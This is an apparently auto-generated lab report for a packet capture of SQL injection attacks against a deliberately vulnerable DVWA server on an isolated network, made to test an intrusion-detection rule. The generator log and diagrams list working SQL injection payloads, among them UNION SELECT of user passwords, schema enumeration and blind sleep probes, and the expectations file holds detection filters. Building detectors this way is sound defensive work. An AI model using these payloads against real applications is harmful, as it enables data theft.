# attack-sqli.pcap

<!-- Written by cyberlab 1.5.0 on 2026-12-03T10:09:51Z; regenerate with: cyberlab doc <lab> attack-sqli.pcap -->

8 SQL injection payloads on sqli (tautologies, UNION SELECT, information_schema, ORDER BY) and 3 on sqli_blind (sleep, boolean); rule 287 fires on each.

| | |
|---|---|
| Mission | DVWA web attacks driven by Selenium (login brute force, XSS, SQL injection) against a real DVWA, and a normal DVWA user, for MMT rules 285-287 |
| Standards | [T1110.001](https://attack.mitre.org/techniques/T1110/001/), [T1190](https://attack.mitre.org/techniques/T1190/), [T1059.007](https://attack.mitre.org/techniques/T1059/007/), [CAPEC-49](https://capec.mitre.org/data/definitions/49.html), [CAPEC-112](https://capec.mitre.org/data/definitions/112.html), [CAPEC-63](https://capec.mitre.org/data/definitions/63.html), [CAPEC-591](https://capec.mitre.org/data/definitions/591.html), [CAPEC-592](https://capec.mitre.org/data/definitions/592.html), [CAPEC-66](https://capec.mitre.org/data/definitions/66.html), [CWE-307](https://cwe.mitre.org/data/definitions/307.html), [CWE-79](https://cwe.mitre.org/data/definitions/79.html), [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| Lab | `285.dvwa_web_attacks` |
| Origin | **lab capture** |
| Created | 2026-12-03T10:09:42Z |
| Frames | 163 (ether, pcap) |
| Duration | 21.899281 seconds (first packet 2026-12-03 10:09:04.558113 UTC) |
| Size | 116301 bytes |
| SHA-256 | `6b0be69f9c53f9120ccdd1bef6c5787ad76d9d2f14f0deba3c1fb466b65fdf87` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.5.0 |

## Who is who

**Attacker `172.22.0.2`** (lab service `generator`, built from `generator-image/`) attacks **Victim `172.22.0.1`** (lab service `victim`, `vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.22.0.2<br/>service generator<br/>built from generator-image/"]
    n1["Victim<br/>172.22.0.1<br/>service victim<br/>vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7"]
  end
  n0 -- "101 frames" --> n1
  n1 -- "62 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.22.0.2` | `ba:b1:bd:d9:58:4c` | `generator` (built from `generator-image/`) | 101 | 62 | Docker, while the lab ran |
| Victim | `172.22.0.1` | `b6:c0:a5:69:e6:f4` | `victim` (`vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7`) | 62 | 101 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1110.001](https://attack.mitre.org/techniques/T1110/001/) | Brute Force: Password Guessing |
| ATT&CK technique | [T1190](https://attack.mitre.org/techniques/T1190/) | Exploit Public-Facing Application |
| ATT&CK technique | [T1059.007](https://attack.mitre.org/techniques/T1059/007/) | Command and Scripting Interpreter: JavaScript (attack.mitre.org, fetched 2026-12-03) |
| Attack pattern (CAPEC) | [CAPEC-49](https://capec.mitre.org/data/definitions/49.html) | Password Brute Forcing |
| Attack pattern (CAPEC) | [CAPEC-112](https://capec.mitre.org/data/definitions/112.html) | Brute Force |
| Attack pattern (CAPEC) | [CAPEC-63](https://capec.mitre.org/data/definitions/63.html) | Cross-Site Scripting (XSS) |
| Attack pattern (CAPEC) | [CAPEC-591](https://capec.mitre.org/data/definitions/591.html) | Reflected XSS |
| Attack pattern (CAPEC) | [CAPEC-592](https://capec.mitre.org/data/definitions/592.html) | Stored XSS |
| Attack pattern (CAPEC) | [CAPEC-66](https://capec.mitre.org/data/definitions/66.html) | SQL Injection (capec.mitre.org, fetched 2026-12-03) |
| Weakness (CWE) | [CWE-307](https://cwe.mitre.org/data/definitions/307.html) | — |
| Weakness (CWE) | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) | — |
| Weakness (CWE) | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) | (not checked) |
| Other | — | no CVE (DVWA is deliberately vulnerable) |

> Entries marked *not checked* could not be opened at their official source when the brief was written: confirm them before relying on them.

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** CAPEC-49 (one password guess after another for one account), CAPEC-591/592 (script in a reflected parameter or a stored guestbook entry), CAPEC-66 (SQL syntax in the id parameter); DVWA source (digininja/DVWA vulnerabilities/brute, xss_r, xss_s, xss_d, sqli, sqli_blind at security low) → a headless Chromium driven by Selenium fills and submits the real DVWA forms. Departure: none for the requests; the guess count is smaller than a 40-minute run (fast and slow pacing traced instead)

## What it contains

- **Protocol:** HTTP/1.1 over TCP 80
- **Made for:** mmt-rule-generator (issue #90 CIC-IDS2017 benchmark, blind writer): test_rule.sh --attack/--benign for rules 285 (password guessing), 286 (XSS), 287 (SQL injection); probe_attrs.sh on tcp.p_payload http.uri
- **Mission scope:** web attacks against DVWA (Damn Vulnerable Web Application) on Apache/PHP/MySQL over cleartext HTTP, driven by a Selenium-controlled browser, for mmt-security rules (issue #90, CIC-IDS2017 Thursday web attacks)
- **Requested:** 2026-12-03: issue #90 web attacks (brute force, XSS, SQLi) for rules 285-288 → attack-brute.pcap, attack-brute-slow.pcap, attack-xss.pcap, attack-sqli.pcap, benign.pcap

### Exchange

30 of 163 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.22.0.2
  participant p1 as Victim<br/>172.22.0.1
  p0->>p1: [1] 0.000 s TCP 34078 → 80 [SYN]
  p0->>p1: [7] 8.282 s TCP 34092 → 80 [SYN]
  p0->>p1: [10] 8.285 s HTTP GET /setup.php HTTP/1.1
  p0->>p1: [12] 8.285 s TCP 34094 → 80 [SYN]
  p1-->>p0: [15] 8.288 s HTTP HTTP/1.1 200 OK  (text/html)
  p0->>p1: [17] 8.300 s HTTP GET /dvwa/css/main.css HTTP/1.1
  p1-->>p0: [18] 8.300 s HTTP HTTP/1.1 200 OK  (text/css)
  p0->>p1: [19] 8.300 s TCP 34096 → 80 [SYN]
  p0->>p1: [22] 8.300 s TCP 34104 → 80 [SYN]
  p0->>p1: [25] 8.300 s HTTP GET /dvwa/js/dvwaPage.js HTTP/1.1
  p0->>p1: [27] 8.301 s HTTP GET /dvwa/images/logo.png HTTP/1.1
  p1-->>p0: [29] 8.301 s HTTP HTTP/1.1 200 OK  (PNG)
  p1-->>p0: [31] 8.301 s HTTP HTTP/1.1 200 OK  (application/javascript)
  p0->>p1: [33] 8.301 s HTTP GET /dvwa/images/spanner.png HTTP/1.1
  p1-->>p0: [35] 8.302 s HTTP HTTP/1.1 200 OK  (PNG)
  p0->>p1: [37] 8.302 s HTTP GET /dvwa/js/add_event_listeners.js HTTP/1.1
  p1-->>p0: [38] 8.302 s HTTP HTTP/1.1 200 OK  (application/javascript)
  p0->>p1: [39] 8.325 s HTTP GET /favicon.ico HTTP/1.1
  p1-->>p0: [40] 8.325 s HTTP HTTP/1.1 200 OK  (image/vnd.microsoft.icon)
  p0->>p1: [43] 8.411 s HTTP POST /setup.php HTTP/1.1  (application/x-www-form-u…
  p1-->>p0: [44] 8.426 s HTTP HTTP/1.1 302 Found
  p0->>p1: [45] 8.428 s HTTP GET /setup.php HTTP/1.1
  p1-->>p0: [46] 8.429 s HTTP HTTP/1.1 200 OK  (text/html)
  p0->>p1: [48] 11.402 s HTTP GET /login.php HTTP/1.1
  p1-->>p0: [49] 11.404 s HTTP HTTP/1.1 200 OK  (text/html)
  p0->>p1: [50] 11.408 s HTTP GET /dvwa/css/login.css HTTP/1.1
  p1-->>p0: [51] 11.408 s HTTP HTTP/1.1 200 OK  (text/css)
  p0->>p1: [52] 11.408 s HTTP GET /dvwa/images/login_logo.png HTTP/1.1
  p1-->>p0: [53] 11.408 s TCP HTTP/1.1 200 OK
  p1-->>p0: [55] 11.408 s HTTP HTTP/1.1 200 OK  (PNG)
  Note over p0,p1: 133 more frame(s) not drawn, 76 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 1 s, all directions"
  x-axis "seconds since the first frame" ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13", "14", "15", "16", "17", "18", "19", "20", "21"]
  y-axis "frames"
  bar [6, 0, 0, 0, 0, 0, 0, 0, 41, 0, 0, 34, 6, 20, 9, 9, 15, 2, 9, 6, 0, 6]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "TCP" : 83
  "HTTP" : 80
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:163 bytes:113669
  ip                                     frames:163 bytes:113669
    tcp                                  frames:163 bytes:113669
      http                               frames:80 bytes:100855
        data-text-lines                  frames:30 bytes:62627
        png                              frames:4 bytes:9523
          tcp.segments                   frames:1 bytes:2200
        media                            frames:3 bytes:3345
        urlencoded-form                  frames:3 bytes:2401
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.22.0.2           <-> 172.22.0.1                62 85 kB         101 28 kB         163 113 kB        0.000000000        21.8993
```

Packets (first 40 of 163) (`tshark -n -r attack-sqli.pcap`):

```text
    1   0.000000   172.22.0.2 → 172.22.0.1   TCP 74 34078 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2809589956 TSecr=0 WS=128
    2   0.000021   172.22.0.1 → 172.22.0.2   TCP 74 80 → 34078 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4125926595 TSecr=2809589956 WS=128
    3   0.000041   172.22.0.2 → 172.22.0.1   TCP 66 34078 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809589956 TSecr=4125926595
    4   0.000065   172.22.0.2 → 172.22.0.1   TCP 66 34078 → 80 [FIN, ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809589956 TSecr=4125926595
    5   0.000200   172.22.0.1 → 172.22.0.2   TCP 66 80 → 34078 [FIN, ACK] Seq=1 Ack=2 Win=65280 Len=0 TSval=4125926595 TSecr=2809589956
    6   0.000227   172.22.0.2 → 172.22.0.1   TCP 66 34078 → 80 [ACK] Seq=2 Ack=2 Win=64256 Len=0 TSval=2809589956 TSecr=4125926595
    7   8.281806   172.22.0.2 → 172.22.0.1   TCP 74 34092 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2809598238 TSecr=0 WS=128
    8   8.281827   172.22.0.1 → 172.22.0.2   TCP 74 80 → 34092 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4125934877 TSecr=2809598238 WS=128
    9   8.281845   172.22.0.2 → 172.22.0.1   TCP 66 34092 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809598238 TSecr=4125934877
   10   8.284766   172.22.0.2 → 172.22.0.1   HTTP 504 GET /setup.php HTTP/1.1 
   11   8.284798   172.22.0.1 → 172.22.0.2   TCP 66 80 → 34092 [ACK] Seq=1 Ack=439 Win=64768 Len=0 TSval=4125934880 TSecr=2809598241
   12   8.285230   172.22.0.2 → 172.22.0.1   TCP 74 34094 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2809598241 TSecr=0 WS=128
   13   8.285242   172.22.0.1 → 172.22.0.2   TCP 74 80 → 34094 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4125934880 TSecr=2809598241 WS=128
   14   8.285251   172.22.0.2 → 172.22.0.1   TCP 66 34094 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809598241 TSecr=4125934880
   15   8.287921   172.22.0.1 → 172.22.0.2   HTTP 2208 HTTP/1.1 200 OK  (text/html)
   16   8.287950   172.22.0.2 → 172.22.0.1   TCP 66 34092 → 80 [ACK] Seq=439 Ack=2143 Win=68480 Len=0 TSval=2809598244 TSecr=4125934883
   17   8.299697   172.22.0.2 → 172.22.0.1   HTTP 449 GET /dvwa/css/main.css HTTP/1.1 
   18   8.299975   172.22.0.1 → 172.22.0.2   HTTP 1511 HTTP/1.1 200 OK  (text/css)
   19   8.300022   172.22.0.2 → 172.22.0.1   TCP 74 34096 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2809598256 TSecr=0 WS=128
   20   8.300034   172.22.0.1 → 172.22.0.2   TCP 74 80 → 34096 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4125934895 TSecr=2809598256 WS=128
   21   8.300044   172.22.0.2 → 172.22.0.1   TCP 66 34096 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809598256 TSecr=4125934895
   22   8.300183   172.22.0.2 → 172.22.0.1   TCP 74 34104 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2809598256 TSecr=0 WS=128
   23   8.300189   172.22.0.1 → 172.22.0.2   TCP 74 80 → 34104 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4125934895 TSecr=2809598256 WS=128
   24   8.300195   172.22.0.2 → 172.22.0.1   TCP 66 34104 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2809598256 TSecr=4125934895
   25   8.300333   172.22.0.2 → 172.22.0.1   HTTP 436 GET /dvwa/js/dvwaPage.js HTTP/1.1 
   26   8.300344   172.22.0.1 → 172.22.0.2   TCP 66 80 → 34094 [ACK] Seq=1 Ack=371 Win=64896 Len=0 TSval=4125934896 TSecr=2809598257
   27   8.300681   172.22.0.2 → 172.22.0.1   HTTP 508 GET /dvwa/images/logo.png HTTP/1.1 
   28   8.300693   172.22.0.1 → 172.22.0.2   TCP 66 80 → 34096 [ACK] Seq=1 Ack=443 Win=64768 Len=0 TSval=4125934896 TSecr=2809598257
   29   8.300890   172.22.0.1 → 172.22.0.2   HTTP 5397 HTTP/1.1 200 OK  (PNG)
   30   8.300898   172.22.0.2 → 172.22.0.1   TCP 66 34096 → 80 [ACK] Seq=443 Ack=5332 Win=74752 Len=0 TSval=2809598257 TSecr=4125934896
   31   8.300965   172.22.0.1 → 172.22.0.2   HTTP 882 HTTP/1.1 200 OK  (application/javascript)
   32   8.300987   172.22.0.2 → 172.22.0.1   TCP 66 34094 → 80 [ACK] Seq=371 Ack=817 Win=63488 Len=0 TSval=2809598257 TSecr=4125934896
   33   8.301264   172.22.0.2 → 172.22.0.1   HTTP 511 GET /dvwa/images/spanner.png HTTP/1.1 
   34   8.301274   172.22.0.1 → 172.22.0.2   TCP 66 80 → 34104 [ACK] Seq=1 Ack=446 Win=64768 Len=0 TSval=4125934896 TSecr=2809598257
   35   8.301608   172.22.0.1 → 172.22.0.2   HTTP 815 HTTP/1.1 200 OK  (PNG)
   36   8.301632   172.22.0.2 → 172.22.0.1   TCP 66 34104 → 80 [ACK] Seq=446 Ack=750 Win=63616 Len=0 TSval=2809598258 TSecr=4125934897
   37   8.302111   172.22.0.2 → 172.22.0.1   HTTP 447 GET /dvwa/js/add_event_listeners.js HTTP/1.1 
   38   8.302353   172.22.0.1 → 172.22.0.2   HTTP 691 HTTP/1.1 200 OK  (application/javascript)
   39   8.324826   172.22.0.2 → 172.22.0.1   HTTP 499 GET /favicon.ico HTTP/1.1 
   40   8.325058   172.22.0.1 → 172.22.0.2   HTTP 1772 HTTP/1.1 200 OK  (image/vnd.microsoft.icon)
… 123 more
```

</details>

## Mechanism: DVWA web attacks through a Selenium-driven browser (password guessing, XSS, SQL injection)

**Who is who:** the attacker is the `generator` service, a headless Chromium driven by Selenium; the victim is the `victim` service, the real DVWA (Apache, PHP, MariaDB in one container). Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as Attacker (generator, Selenium + Chromium)
  participant V as Victim (DVWA)
  A->>V: GET /setup.php, POST create_db (reset)
  A->>V: POST /login.php admin/password, POST /security.php low
  loop each guess or payload
    A->>V: form submit (GET ?username=..&password=.. / ?id=.. / ?name=.., or POST guestbook)
    V-->>A: 200 page (failure message, query rows or the reflected text)
  end
```

The browser fills and submits DVWA's own forms, so every request carries real browser headers, cookies (PHPSESSID, security=low) and the form's encoding (spaces as +, quotes as %27, < as %3C). Password guessing repeats the login form with a new password each time; DVWA at security low has no lockout and no delay, and answers each wrong guess with "Username and/or password incorrect." (brute page) or a redirect to the login page with "Login failed" (login.php). XSS puts HTML or script in a parameter that DVWA writes back into the page unescaped (reflected: name; stored: the guestbook; DOM: default). SQL injection puts SQL syntax in the id parameter that DVWA pastes into its query.

What a detector keys on: for guessing, many different password values from one client to one server in a short time (a person retries two or three times); for XSS and SQLi, markup or SQL grammar in a parameter value, after URL decoding.

### In this trace

```mermaid
sequenceDiagram
  participant A as Attacker (generator)
  participant V as Victim (DVWA)
  loop 8 payloads, 0.5 s apart
    A->>V: GET /vulnerabilities/sqli/?id=1' union select user, password from users#&Submit=Submit
    V-->>A: 200 rows or SQL error
  end
  loop 3 blind payloads
    A->>V: GET /vulnerabilities/sqli_blind/?id=1' and sleep(1)#&Submit=Submit
  end
```

A short burst (under a minute): rule 287 fires on each payload request.

### References

- [T1110.001 Brute Force: Password Guessing](https://attack.mitre.org/techniques/T1110/001/) — guessing passwords for one account
- [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) — SQL injection against a web application
- [T1059.007 Command and Scripting Interpreter: JavaScript](https://attack.mitre.org/techniques/T1059/007/) — script run in the victim's browser by XSS
- [CAPEC-49 Password Brute Forcing](https://capec.mitre.org/data/definitions/49.html), [CAPEC-112 Brute Force](https://capec.mitre.org/data/definitions/112.html)
- [CAPEC-63 Cross-Site Scripting](https://capec.mitre.org/data/definitions/63.html), [CAPEC-591 Reflected XSS](https://capec.mitre.org/data/definitions/591.html), [CAPEC-592 Stored XSS](https://capec.mitre.org/data/definitions/592.html)
- [CAPEC-66 SQL Injection](https://capec.mitre.org/data/definitions/66.html)
- [CWE-307](https://cwe.mitre.org/data/definitions/307.html), [CWE-79](https://cwe.mitre.org/data/definitions/79.html), [CWE-89](https://cwe.mitre.org/data/definitions/89.html) (links not checked)
- [DVWA source](https://github.com/digininja/DVWA) — vulnerabilities/brute, xss_r, xss_s, xss_d, sqli, sqli_blind (security low)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "http.request.uri contains \"/vulnerabilities/sqli/?id=\" && http.request.uri matches \"(?i)(%27|')\"", "min": 8, "claim": "8 SQL injection payloads on sqli"},
  {"filter": "http.request.uri contains \"/vulnerabilities/sqli_blind/?id=\" && http.request.uri matches \"(?i)(%27|')\"", "min": 3, "claim": "3 blind SQL injection payloads"},
  {"filter": "http.request.uri matches \"(?i)union\"", "min": 4, "claim": "UNION SELECT payloads"},
  {"filter": "http.request.uri matches \"(?i)(%3Cscript|<script)\"", "max": 0, "claim": "no XSS"},
  {"filter": "http", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 163 frames (1..30000)
- PASS 'http.request.uri contains "/vulnerabilities/sqli/?id=" && http.request.uri matches "(?i)(%27|')"' matches 8 frame(s), expected 8..∞ [claim: 8 SQL injection payloads on sqli]
- PASS 'http.request.uri contains "/vulnerabilities/sqli_blind/?id=" && http.request.uri matches "(?i)(%27|')"' matches 3 frame(s), expected 3..∞ [claim: 3 blind SQL injection payloads]
- PASS 'http.request.uri matches "(?i)union"' matches 4 frame(s), expected 4..∞ [claim: UNION SELECT payloads]
- PASS 'http.request.uri matches "(?i)(%3Cscript|<script)"' matches 0 frame(s), expected 0..0 [claim: no XSS]
- PASS 'http' matches 80 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack-sqli"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack-sqli.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 7 checks, PASS"]
  s6["out/attack-sqli.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — rate and window rules need real server timing and browser framing; the payload rules need the real DVWA forms' encodings
- **Server/client:** vulnerables/web-dvwa@sha256:dae203fe1164 (DVWA 1.10 on Apache 2.4/PHP/MariaDB); generator built from python:3.12-slim + Debian chromium + chromium-driver + selenium 4.27.1
- **Command:** `cyberlab run <lab> attack-sqli`
- **Environment:** `MODE=attack-sqli`, `PCAP=attack-sqli`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack-sqli.pcap tcp port 80` (network of `service:victim`) |
| generator | built from `generator-image/Dockerfile` | `python /lab/selenium_dvwa.py attack-sqli` |
| victim | `vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:028317914509` | built locally (rebuild it from its Dockerfile) | linux/amd64 |
| `cyberlab-285-dvwa-web-attacks-generator:latest` | `sha256:abba30de7a89` | built locally (rebuild it from its Dockerfile) | linux/amd64 |
| `vulnerables/web-dvwa:latest` | `sha256:dae203fe1164` | `vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7` | linux/amd64 |
| base `python:3.12-slim@sha256:5e2bdb1b0d542d5039cffb8181c65930093949194a65c365dfb1b0fe13a4fa5b` | `sha256:5e2bdb1b0d54` | `python@sha256:5e2bdb1b0d542d5039cffb8181c65930093949194a65c365dfb1b0fe13a4fa5b` | linux/amd64 |

- **Tools image:** `cyberlab/tools:local` `sha256:028317914509` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.9.3 on linux/x86_64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `558357540b845111…` | same |
| [`selenium_dvwa.py`](../selenium_dvwa.py) | `b600308432a32477…` | same |
| [`generator-image/Dockerfile`](../generator-image/Dockerfile) | `32b3714a1c5522eb…` | same |

Generator output (last 12 lines of [`attack-sqli.generator.log`](attack-sqli.generator.log)):

```text
sent /vulnerabilities/sqli/ 1' or '1'='1
sent /vulnerabilities/sqli/ ' or 1=1#
sent /vulnerabilities/sqli/ 1' union select user, password from user
sent /vulnerabilities/sqli/ 1' and 1=0 union select null, version()#
sent /vulnerabilities/sqli/ %' or '0'='0
sent /vulnerabilities/sqli/ ' union select table_name, null from inf
sent /vulnerabilities/sqli/ 1' order by 3#
sent /vulnerabilities/sqli/ 1' union select database(), user()#
sent /vulnerabilities/sqli_blind/ 1' and sleep(1)#
sent /vulnerabilities/sqli_blind/ 1' and 1=1#
sent /vulnerabilities/sqli_blind/ 1' and substring(version(),1,1)='5'#
done attack-sqli
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.5.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`285.dvwa_web_attacks`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack-sqli` with the copy as `<lab-dir>`. It regenerates `out/attack-sqli.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
